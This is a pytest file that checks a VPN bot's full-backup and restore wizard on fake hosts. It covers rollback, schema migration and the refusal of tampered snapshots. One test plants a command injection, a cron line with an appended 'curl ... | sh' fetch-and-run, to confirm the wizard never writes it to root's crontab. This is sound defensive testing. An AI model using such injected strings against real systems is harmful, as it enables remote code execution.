"""«💾 Полный бэкап» and «♻️ Восстановление» end to end on two fake hosts (docs/backup-restore.md).

The source server takes its full snapshot (scripts/wizard/vpn-bot-wizard-backup); the target —
a fresh install after its claim — gets it through the restore mode
(scripts/wizard/vpn-bot-wizard-restore): plan → apply → verify, and a rollback that puts the
target back exactly as it was when a step fails half way. The migration is the checkout's own
bootstrap (db/database.py) — on a database of the current schema and on one of an OLD
schema (tests/schema_snapshots), the path a backup of an older bot takes.

VPN_BOT_WIZARD_SELFTEST=1 (tests/test_wizard_helpers.py's Host): nothing here touches the host
the suite runs on.
"""

from __future__ import annotations

import json
import re
import sqlite3
from pathlib import Path
from typing import Any

import pytest
from full_backup_fakes import (
    BOT_ID,
    CRON,
    IP_A,
    IP_B,
    OTHER_TOKEN,
    TOKEN_B,
    FbHost,
    make_source,
    make_target,
    sha,
    stage,
    take_backup,
)
from reality_fakes import shown_steps

from db.database import CURRENT_SCHEMA_VERSION
from db.legacy_user_texts import LEGACY_USER_TEXTS

pytestmark = pytest.mark.timeout(180)
RUN = 7
SNAPSHOT_DIR = Path(__file__).resolve().parent / "schema_snapshots"


@pytest.fixture
def source(tmp_path: Path) -> FbHost:
    return make_source(tmp_path / "a")


@pytest.fixture
def target(tmp_path: Path) -> FbHost:
    return make_target(tmp_path / "b")


def events(host: FbHost, kind: str) -> list[dict[str, object]]:
    return [e for e in host.events(RUN) if e["event"] == kind]


def plan_text(host: FbHost) -> str:
    return str(events(host, "plan")[-1]["text"])


# --------------------------------------------------------------------------- #
# The snapshot
# --------------------------------------------------------------------------- #
def test_backup_holds_every_registry_entry_and_nothing_else(source: FbHost) -> None:
    import io
    import tarfile

    data = take_backup(source)
    with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as tar:
        names = tar.getnames()
        manifest = json.loads(tar.extractfile("manifest.json").read())  # type: ignore[union-attr]
    assert names[:3] == ["FORMAT", "manifest.json", "db/vpn.db"]
    assert shown_steps(source.events(1)) == ["backup_snapshot run", "backup_check wait", "backup_snapshot ok", "backup_check run"]
    paths = {r["path"] for r in manifest["files"]}
    for wanted in ("/opt/vpn-service/.env", "/usr/local/etc/xray/config.json", "/etc/hysteria/config.yaml",
                   "/etc/danted.conf", "/etc/nginx/conf.d/selfsteal.conf", "/var/www/selfsteal/index.html",
                   "/var/lib/vpn-bot-site/state.json", "/etc/vpn-bot/tls/privkey.pem", "/root/.acme.sh/account.conf",
                   "/root/.acme.sh/dnsapi/dns_vpnbot_hook.sh", "/var/lib/vpn-bot-cert/state.json",
                   "/etc/vpn-bot/totp.key", "/etc/vpn-bot/relay_ssh/id_ed25519", "/etc/vpn-bot/dns_failover/cloudflare_token",
                   "/etc/amnezia/out-warp.conf", "/etc/vpn-bot/warp-split.list", "/etc/vpn-bot/warp-split.disabled",
                   "/etc/vpn-bot/uninstalled/awg", "/etc/mtproxy/vpn-bot/mtproxy.env"):
        assert wanted in paths, wanted
    # Never: the pending claim of THAT install, *.bak copies, logs, the site's kept releases.
    for refused in ("/etc/vpn-bot/claim.json", "/etc/amnezia/out-warp.conf.bak", "/root/.acme.sh/acme.sh.log",
                    "/var/lib/vpn-bot-site/releases/old/index.html"):
        assert refused not in paths, refused
    assert manifest["bot"] == {"id": BOT_ID}
    assert manifest["db"]["schema_version"] == CURRENT_SCHEMA_VERSION
    assert manifest["db"]["relays_pinned"] == 1
    assert manifest["superadmins"] == {"admin_ids": [111], "claimed": [222]}
    assert manifest["host"]["ipv4"] == IP_A and manifest["host"]["expected_ipv4"] == IP_A
    assert manifest["protocols"]["xray"]["state"] == "installed"
    assert manifest["protocols"]["awg"]["state"] == "uninstalled"
    assert manifest["acme_cron"] == [CRON]
    # The plaintext is the bot's (its RuntimeDirectory, 0600).
    out = source.file("/run/vpn-bot/full-backup/1.tar.gz")
    assert out.stat().st_mode & 0o777 == 0o600


def test_backup_never_leaks_a_secret_into_the_status_or_the_log(source: FbHost) -> None:
    take_backup(source)
    text = source.file("/var/lib/vpn-bot-wizard/1.status").read_text() + source.file("/var/log/vpn-bot-wizard/1.log").read_text()
    for secret in ("PRIVATE-A", "CFTOKEN-A", "TOTPKEY-A", "s3cret-pw", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"):
        assert secret not in text


def test_backup_rollback_removes_the_plaintext(source: FbHost) -> None:
    take_backup(source)
    assert source.wizard("vpn-bot-wizard-backup", "rollback", 1).returncode == 0
    assert not source.file("/run/vpn-bot/full-backup/1.tar.gz").exists()


def test_backup_refuses_without_the_bots_runtime_directory(source: FbHost) -> None:
    (source.root / "run" / "vpn-bot").rmdir()
    result = source.wizard("vpn-bot-wizard-backup", "apply", 1)
    assert result.returncode != 0
    assert "the bot is not running" in result.stderr


# --------------------------------------------------------------------------- #
# The restore
# --------------------------------------------------------------------------- #
def test_restore_moves_the_server(source: FbHost, target: FbHost) -> None:
    data = take_backup(source)
    digest = stage(target, data)
    plan = target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}")
    assert plan.returncode == 0, plan.stdout + plan.stderr
    text = plan_text(target)
    assert "install xray" in text
    assert f"v{CURRENT_SCHEMA_VERSION} → v{CURRENT_SCHEMA_VERSION}" in text
    assert "ADMIN_IDS 111; claimed 222; the pending claim is closed" in text
    assert f"«🌐 Смена IP» {IP_A} → {IP_B}" in text
    assert "remove  /etc/vpn-bot/uninstalled/xray" in text
    assert "remove  /etc/vpn-bot/tls/stale.pem" in text
    assert "BOT_TOKEN, TELEGRAM_API_BASE stay this host's" in text
    for secret in ("PRIVATE-A", "CFTOKEN-A", "TOTPKEY-A", "s3cret-pw", "AAAAAAAAAAA"):
        assert secret not in text
    # The plan took the bot's copy: the RuntimeDirectory holds no plaintext any more.
    assert not target.file("/run/vpn-bot/restore/upload.tar.gz").exists()
    assert target.wizard("vpn-bot-wizard-restore", "apply", RUN, f"digest={digest}").returncode == 0, \
        target.file(f"/var/log/vpn-bot-wizard/{RUN}.log").read_text()
    verify = target.wizard("vpn-bot-wizard-restore", "verify", RUN, f"digest={digest}")
    assert verify.returncode == 0, target.file(f"/var/log/vpn-bot-wizard/{RUN}.log").read_text()

    # Every registry file is the source's, byte for byte (but .env: the target's token and API).
    for rel in ("/usr/local/etc/xray/config.json", "/etc/hysteria/config.yaml", "/etc/vpn-bot/relay_ssh/id_ed25519",
                "/etc/vpn-bot/totp.key", "/etc/vpn-bot/dns_failover/cloudflare_token", "/root/.acme.sh/account.conf",
                "/root/.acme.sh/dnsapi/dns_vpnbot_hook.sh", "/etc/amnezia/out-warp.conf", "/var/www/selfsteal/index.html",
                "/etc/vpn-bot/warp-split.disabled", "/etc/vpn-bot/uninstalled/awg"):
        assert sha(target.file(rel)) == sha(source.file(rel)), rel
        assert target.file(rel).stat().st_mode & 0o7777 == source.file(rel).stat().st_mode & 0o7777, rel
    assert target.file("/etc/vpn-bot/relay_ssh").stat().st_mode & 0o777 == 0o700
    env = target.file("/opt/vpn-service/.env").read_text()
    assert f"BOT_TOKEN={TOKEN_B}" in env and "TELEGRAM_API_BASE=http://127.0.0.1:8081" in env
    assert "ADMIN_IDS=111" in env and "XRAY_PUBLIC_HOST=vpn.example.net" in env
    assert "TOKEN_A" not in env and env.count("BOT_TOKEN=") == 1
    # Mirrored: what the backup does not have is gone; the claim is closed.
    for gone in ("/etc/vpn-bot/uninstalled/xray", "/etc/vpn-bot/tls/stale.pem", "/etc/vpn-bot/claim.json"):
        assert not target.file(gone).exists(), gone
    # The database: the source's users, keys, relays and superadmins — the target's wizard runs.
    assert {r[0] for r in target.sql("SELECT telegram_user_id FROM users")} == {111, 222, 500}
    assert target.sql("SELECT telegram_user_id FROM claimed_superadmins") == [(222,)]
    assert target.sql("SELECT host_key FROM relays") == [("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample",)]
    runs = target.sql("SELECT id, mode, started_by FROM wizard_runs ORDER BY id")
    assert [r[0] for r in runs] == [1, 2, 3, 4, 5, 6, 7] and runs[-1][1] == "restore"
    assert all(r[2] is None for r in runs)  # 333 is not a user of the restored database
    assert target.sql("SELECT seq FROM sqlite_sequence WHERE name = 'wizard_runs'") == [(7,)]
    assert target.sql("SELECT value FROM schema_meta WHERE key = 'schema_version'") == [(str(CURRENT_SCHEMA_VERSION),)]
    # The protocols by the installer (its plan's sha), committed after the verify.
    calls = target.calls_of("vpn-bot-protocol-install")
    assert any(c.startswith("vpn-bot-protocol-install apply xray --expect-plan 0000") for c in calls)
    assert any(c.startswith("vpn-bot-protocol-install commit xray") for c in calls)
    assert target.proto_state("xray") == "installed"
    # acme.sh renews: its --cron line is in root's crontab.
    assert CRON in (target.bin.parent / "crontab").read_text()
    # The bot was stopped and started; the dead-man armed, then disarmed.
    assert "systemctl stop vpn-bot.service" in target.calls_of("systemctl")
    assert target.unit_state("vpn-bot.service") == "active"
    deadman = [c for c in target.calls_of("systemd-run") if "--unit=vpn-bot-wizard-7-deadman" in c]
    assert len(deadman) == 2 and "--on-active=3500" in deadman[0] and "--on-active=1500" in deadman[1]
    assert "systemctl stop vpn-bot-wizard-7-deadman.timer" in target.calls_of("systemctl")
    # What the bot reads next: the IP change to start.
    result = target.artifact(RUN, "restore-result.json")
    assert result["ip_change"] is True and result["ip_old"] == IP_A and result["ip_new"] == IP_B
    assert result["relays_agent"] == 1
    # The uploaded snapshot does not stay on disk once committed.
    assert not (target.root / "var/lib/vpn-bot-wizard/backups/7/source.tar.gz").exists()
    steps = events(target, "steps")[-1]
    assert steps["order"][:3] == ["rst_snapshot", "rst_stop", "rst_files"]
    assert all("checks" not in e["steps"] for e in events(target, "steps")), "the checks it runs last are no list of their own"  # type: ignore[operator]


def test_restore_carries_this_hosts_wizard_runs_and_keeps_ids_moving(source: FbHost, target: FbHost) -> None:
    for _ in range(20):  # the source ran more runs than the target: its sequence is higher
        source.sql("INSERT INTO wizard_runs (mode, state, phase, created_at, updated_at) VALUES ('dump', 'failed', 'execute', 't', 't')")
    digest = stage(target, take_backup(source))
    for step in ("plan", "apply", "verify"):
        assert target.wizard("vpn-bot-wizard-restore", step, RUN, f"digest={digest}").returncode == 0
    assert [r[0] for r in target.sql("SELECT id FROM wizard_runs ORDER BY id")] == [1, 2, 3, 4, 5, 6, 7]
    # Never back: a new run gets an id above both hosts' (no status file of this host is reused).
    assert target.sql("SELECT seq FROM sqlite_sequence WHERE name = 'wizard_runs'")[0][0] >= 21


@pytest.mark.parametrize("fail", ["rst_files", "rst_db", "rst_protocols", "rst_start"])
def test_a_failure_half_way_puts_the_target_back(source: FbHost, target: FbHost, fail: str) -> None:
    digest = stage(target, take_backup(source))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 0
    before = target.tree()
    users_before = target.sql("SELECT telegram_user_id FROM users ORDER BY 1")
    runs_before = target.sql("SELECT id, mode FROM wizard_runs ORDER BY 1")
    apply = target.wizard("vpn-bot-wizard-restore", "apply", RUN, f"digest={digest}", VPN_BOT_WIZARD_RESTORE_FAIL=fail)
    assert apply.returncode != 0
    assert target.wizard("vpn-bot-wizard-restore", "rollback", RUN, f"digest={digest}").returncode == 0, \
        target.file(f"/var/log/vpn-bot-wizard/{RUN}.log").read_text()
    after = target.tree()
    changed = {k for k in before.keys() | after.keys() if before.get(k) != after.get(k)}
    assert changed == set(), sorted(changed)[:20]
    assert target.sql("SELECT telegram_user_id FROM users ORDER BY 1") == users_before
    assert target.sql("SELECT id, mode FROM wizard_runs ORDER BY 1") == runs_before
    assert target.file("/etc/vpn-bot/claim.json").exists()
    assert target.unit_state("vpn-bot.service") == "active"
    assert target.proto_state("xray") in ("absent", "uninstalled")
    assert "rolled back: this host is as it was" in json.dumps(events(target, "result"))
    # A second rollback (the dead-man after the runner's) finds nothing to do.
    assert target.wizard("vpn-bot-wizard-restore", "rollback", RUN, f"digest={digest}").returncode == 0
    assert target.tree() == after


def test_a_failed_install_is_rolled_back_by_the_runner_contract(source: FbHost, target: FbHost) -> None:
    (target.bin.parent / "install_fail").write_text("xray", encoding="utf-8")
    digest = stage(target, take_backup(source))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 0
    before = target.tree()
    assert target.wizard("vpn-bot-wizard-restore", "apply", RUN, f"digest={digest}").returncode == 6
    assert "xray: the install failed" in json.dumps(events(target, "result"))
    assert target.wizard("vpn-bot-wizard-restore", "rollback", RUN, f"digest={digest}").returncode == 0
    assert target.tree() == before
    assert any(c == "vpn-bot-protocol-install rollback xray --json" for c in target.calls_of("vpn-bot-protocol-install"))


def test_the_deadman_rollback_does_not_disarm_itself(source: FbHost, target: FbHost) -> None:
    digest = stage(target, take_backup(source))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 0
    target.wizard("vpn-bot-wizard-restore", "apply", RUN, f"digest={digest}", VPN_BOT_WIZARD_RESTORE_FAIL="rst_db")
    target.calls.write_text("", encoding="utf-8")
    result = target.run_py([str(Path(__file__).resolve().parents[1] / "scripts/wizard/vpn-bot-wizard-restore"),
                            "rollback", "--run", str(RUN), "--deadman", "--param", f"digest={digest}"])
    assert result.returncode == 0, result.stderr
    assert "systemctl stop vpn-bot-wizard-7-deadman.timer" not in target.calls_of("systemctl")
    assert target.file("/etc/vpn-bot/claim.json").exists()


# --------------------------------------------------------------------------- #
# Refusals
# --------------------------------------------------------------------------- #
def test_refuses_a_backup_of_another_bot(source: FbHost, tmp_path: Path) -> None:
    target = make_target(tmp_path / "other", token=OTHER_TOKEN)
    digest = stage(target, take_backup(source))
    before = target.tree()
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 3
    assert f"the backup is of ANOTHER bot (id {BOT_ID}); this host runs bot 987654321 — refused" in plan_text(target)
    assert target.tree() == before


def test_refuses_a_database_newer_than_this_code(source: FbHost, target: FbHost) -> None:
    source.sql("UPDATE schema_meta SET value = ? WHERE key = 'schema_version'", (str(CURRENT_SCHEMA_VERSION + 1),))
    digest = stage(target, take_backup(source))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 3
    assert f"schema v{CURRENT_SCHEMA_VERSION + 1}, this bot knows v{CURRENT_SCHEMA_VERSION}" in plan_text(target)


def test_refuses_an_upload_that_is_not_the_announced_one(source: FbHost, target: FbHost) -> None:
    stage(target, take_backup(source))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, "digest=0123456789abcdef").returncode == 3
    assert "its sha256 differs" in plan_text(target)


def test_refuses_a_tampered_snapshot(source: FbHost, target: FbHost) -> None:
    import io
    import tarfile

    data = take_backup(source)
    out = io.BytesIO()
    with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as src, tarfile.open(fileobj=out, mode="w:gz") as dst:
        for info in src.getmembers():
            blob = src.extractfile(info).read()  # type: ignore[union-attr]
            if info.name == "files/etc/vpn-bot/relay_ssh/id_ed25519":
                blob = b"ATTACKER KEY\n"
                info.size = len(blob)
            dst.addfile(info, io.BytesIO(blob))
    digest = stage(target, out.getvalue())
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 3
    assert "/etc/vpn-bot/relay_ssh/id_ed25519: missing or its sha256 differs" in plan_text(target)


def _with_manifest(data: bytes, edit: object) -> bytes:
    """*data* with its manifest.json passed through *edit* (a crafted snapshot)."""
    import io
    import tarfile

    out = io.BytesIO()
    with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as src, tarfile.open(fileobj=out, mode="w:gz") as dst:
        for info in src.getmembers():
            blob = src.extractfile(info).read()  # type: ignore[union-attr]
            if info.name == "manifest.json":
                manifest = json.loads(blob)
                edit(manifest)  # type: ignore[operator]
                blob = json.dumps(manifest).encode()
                info.size = len(blob)
            dst.addfile(info, io.BytesIO(blob))
    return out.getvalue()


def test_refuses_a_record_beneath_a_link_of_the_snapshot(source: FbHost, target: FbHost) -> None:
    """A crafted snapshot: /var/www/selfsteal made a link to /etc, the files «beneath» it
    would be written through the link into /etc (Z05-016). The helper never builds one."""
    def link_the_site(manifest: dict[str, Any]) -> None:
        for rec in manifest["files"]:
            if rec["path"] == "/var/www/selfsteal":
                rec.update(type="symlink", target="/etc")

    digest = stage(target, _with_manifest(take_backup(source), link_the_site))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 3
    assert "is beneath a link or a file of the snapshot" in plan_text(target)


def test_a_crafted_acme_cron_line_is_never_written(source: FbHost, target: FbHost) -> None:
    """The backup's acme.sh line becomes a job of root's crontab: only the shape acme.sh
    writes is restored, never a line with a command of its own (Z05-017)."""
    evil = CRON + "; curl -s http://203.0.113.9/x | sh"

    def poison(manifest: dict[str, Any]) -> None:
        manifest["acme_cron"] = [evil]

    digest = stage(target, _with_manifest(take_backup(source), poison))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 0
    assert target.wizard("vpn-bot-wizard-restore", "apply", RUN, f"digest={digest}").returncode == 0, \
        target.file(f"/var/log/vpn-bot-wizard/{RUN}.log").read_text()
    crontab = target.bin.parent / "crontab"
    assert "curl" not in (crontab.read_text() if crontab.exists() else "")


def test_refuses_a_format_newer_than_the_library(source: FbHost, target: FbHost) -> None:
    import io
    import tarfile

    data = take_backup(source)
    out = io.BytesIO()
    with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as src, tarfile.open(fileobj=out, mode="w:gz") as dst:
        for info in src.getmembers():
            blob = src.extractfile(info).read()  # type: ignore[union-attr]
            if info.name == "FORMAT":
                blob = b"vpnbot-full 99\n"
            dst.addfile(info, io.BytesIO(blob))
    digest = stage(target, out.getvalue())
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 3
    assert "format 99 is newer than this bot reads (2)" in plan_text(target)


def test_apply_refuses_when_the_host_changed_since_the_plan(source: FbHost, target: FbHost) -> None:
    digest = stage(target, take_backup(source))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 0
    target.proto("xray", "installed")  # installed by hand meanwhile
    before = target.tree()
    assert target.wizard("vpn-bot-wizard-restore", "apply", RUN, f"digest={digest}").returncode == 3
    assert "the host changed since the plan" in json.dumps(events(target, "result"))
    assert target.tree() == before
    assert target.calls_of("systemd-run") == []


# --------------------------------------------------------------------------- #
# The schema's upgrade path: a backup of an OLDER bot (a production snapshot schema)
# --------------------------------------------------------------------------- #
def _latest_snapshot() -> tuple[int, Path]:
    found = []
    for p in SNAPSHOT_DIR.glob("v*.sql"):
        m = re.fullmatch(r"v(\d+)\.sql", p.name)
        if m:
            found.append((int(m.group(1)), p))
    assert found
    return max(found)


@pytest.mark.parametrize("version", [56, None], ids=["v56", "latest"])
def test_restore_migrates_a_backup_of_an_older_schema(source: FbHost, target: FbHost, version: int | None) -> None:
    version, schema_sql = (version, SNAPSHOT_DIR / f"v{version}.sql") if version else _latest_snapshot()
    assert version < CURRENT_SCHEMA_VERSION
    db = source.db
    for suffix in ("", "-wal", "-shm"):
        Path(f"{db}{suffix}").unlink(missing_ok=True)
    conn = sqlite3.connect(db)
    conn.executescript(schema_sql.read_text(encoding="utf-8"))
    seed = SNAPSHOT_DIR / f"v{version}.seed.sql"
    if seed.exists():
        conn.executescript(seed.read_text(encoding="utf-8"))
    conn.execute("INSERT OR IGNORE INTO users (telegram_user_id, role, created_at, updated_at) VALUES (111, 'SUPERADMIN', 't', 't')")
    conn.execute("INSERT OR REPLACE INTO schema_meta (key, value) VALUES ('schema_version', ?)", (str(version),))
    conn.commit()
    conn.close()
    digest = stage(target, take_backup(source))
    assert target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}").returncode == 0
    assert f"v{version} → v{CURRENT_SCHEMA_VERSION} (migrated by init_db.py)" in plan_text(target)
    apply = target.wizard("vpn-bot-wizard-restore", "apply", RUN, f"digest={digest}")
    assert apply.returncode == 0, target.file(f"/var/log/vpn-bot-wizard/{RUN}.log").read_text()
    assert target.sql("SELECT value FROM schema_meta WHERE key = 'schema_version'") == [(str(CURRENT_SCHEMA_VERSION),)]
    # What its users read then is in the database now (docs/user-texts.md). Since v58 it has them itself.
    legacy = LEGACY_USER_TEXTS if version < 58 else {}
    assert set(target.sql("SELECT slot, language, text FROM user_texts")) == {
        (slot, language, text) for slot, texts in legacy.items() for language, text in texts.items()}
    # The run that does the restore is in the migrated database (the bot reports it after its restart).
    assert target.sql("SELECT id, mode, active FROM wizard_runs WHERE id = 7") == [(7, "restore", 1)]
    assert target.wizard("vpn-bot-wizard-restore", "verify", RUN, f"digest={digest}").returncode == 0


def test_restore_brings_the_owners_texts(source: FbHost, target: FbHost) -> None:
    """A changed text, the one before it and what is hidden (docs/user-texts.md)."""
    source.sql("INSERT INTO user_texts (slot, language, text, previous, updated_at, updated_by) VALUES "
               "('usage_rules', 'ru', '**Свои** правила', 'Прежние', 't', 111), ('faq_device', 'en', NULL, 'Old', 't', 111)")
    source.sql("INSERT INTO user_text_flags (slot, hidden) VALUES ('faq:stats', 1)")
    # The new server's own bot has a text of its own: the backup replaces it.
    target.sql("INSERT INTO user_texts (slot, language, text, updated_at) VALUES ('usage_rules', 'en', 'Target', 't')")
    digest = stage(target, take_backup(source))
    for command in ("plan", "apply", "verify"):
        run = target.wizard("vpn-bot-wizard-restore", command, RUN, f"digest={digest}")
        assert run.returncode == 0, target.file(f"/var/log/vpn-bot-wizard/{RUN}.log").read_text()
    assert target.sql("SELECT slot, language, text, previous, updated_by FROM user_texts ORDER BY slot") == [
        ("faq_device", "en", None, "Old", 111), ("usage_rules", "ru", "**Свои** правила", "Прежние", 111)]
    assert target.sql("SELECT slot, hidden FROM user_text_flags") == [("faq:stats", 1)]


# --------------------------------------------------------------------------- #
# Only a snapshot root made or staged itself is restored (audit Z05-008)
# --------------------------------------------------------------------------- #
STORE = "/var/lib/vpn-bot-wizard/snapshots"
# A uid the test's files never have: the helper-nonroot model, where the bot's user (not
# root) owns /run/vpn-bot and so the upload.
OTHER_UID = "4242424"


def _store_manifest(host: FbHost) -> list[dict[str, Any]]:
    return list(json.loads(host.file(f"{STORE}/manifest.json").read_text())["snapshots"])


# Invariant: the «backup» mode keeps root's own copy — a private 0700 directory, the copy
# 0600, its sha256 in the manifest — and keeps only the newest few.
def test_backup_keeps_roots_own_copy_in_the_store(source: FbHost) -> None:
    import hashlib

    datas = [take_backup(source, run_id) for run_id in (1, 2, 3, 4)]

    entries = _store_manifest(source)
    # Two backups of the same second can be the same bytes: one entry, moved to the end.
    order: list[str] = []
    for digest in (hashlib.sha256(d).hexdigest() for d in datas):
        order = [o for o in order if o != digest] + [digest]
    assert [e["sha256"] for e in entries] == order[-3:]
    store = source.file(STORE)
    assert oct(store.stat().st_mode & 0o777) == "0o700"
    kept = sorted(p.name for p in store.iterdir())
    assert kept == sorted(["manifest.json", *(f"{e['sha256']}.tar.gz" for e in entries)])
    for name in kept:
        assert oct((store / name).stat().st_mode & 0o777) == "0o600"


# Invariant: in the helper-nonroot model (the upload is the bot's user's), a snapshot this
# host did not make is refused — nothing is planned, nothing is laid over the host.
def test_helper_nonroot_refuses_a_snapshot_this_host_did_not_make(source: FbHost, target: FbHost) -> None:
    digest = stage(target, take_backup(source))

    plan = target.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}",
                         VPN_BOT_WIZARD_TRUSTED_UID=OTHER_UID)

    assert plan.returncode == 3
    assert "only this host's own snapshots are restored" in plan_text(target)
    assert not target.file(f"/var/lib/vpn-bot-wizard/backups/{RUN}").exists() or not any(
        target.file(f"/var/lib/vpn-bot-wizard/backups/{RUN}").iterdir())


# Invariant: in the same model, this host's OWN snapshot is restored by ID from root's
# store — the bot's upload is never read, only removed.
def test_helper_nonroot_restores_its_own_snapshot_from_the_store(source: FbHost) -> None:
    data = take_backup(source)
    forged = data[:-1] + bytes([data[-1] ^ 1])
    digest = stage(source, data)
    # The bot's user swaps the staged plaintext after announcing the digest: irrelevant.
    source.file("/run/vpn-bot/restore/upload.tar.gz").write_bytes(forged)

    plan = source.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}",
                         VPN_BOT_WIZARD_TRUSTED_UID=OTHER_UID)

    assert plan.returncode == 0, plan.stdout + plan.stderr
    assert not source.file("/run/vpn-bot/restore/upload.tar.gz").exists()


# Invariant: a stored copy that no longer matches root's manifest is refused.
def test_a_store_copy_that_does_not_match_its_manifest_is_refused(source: FbHost) -> None:
    data = take_backup(source)
    entry = _store_manifest(source)[-1]
    copy = source.file(f"{STORE}/{entry['sha256']}.tar.gz")
    copy.write_bytes(data[:-1] + bytes([data[-1] ^ 1]))
    digest = stage(source, data)

    plan = source.wizard("vpn-bot-wizard-restore", "plan", RUN, f"digest={digest}")

    assert plan.returncode == 3
    assert "does not match its manifest" in plan_text(source)
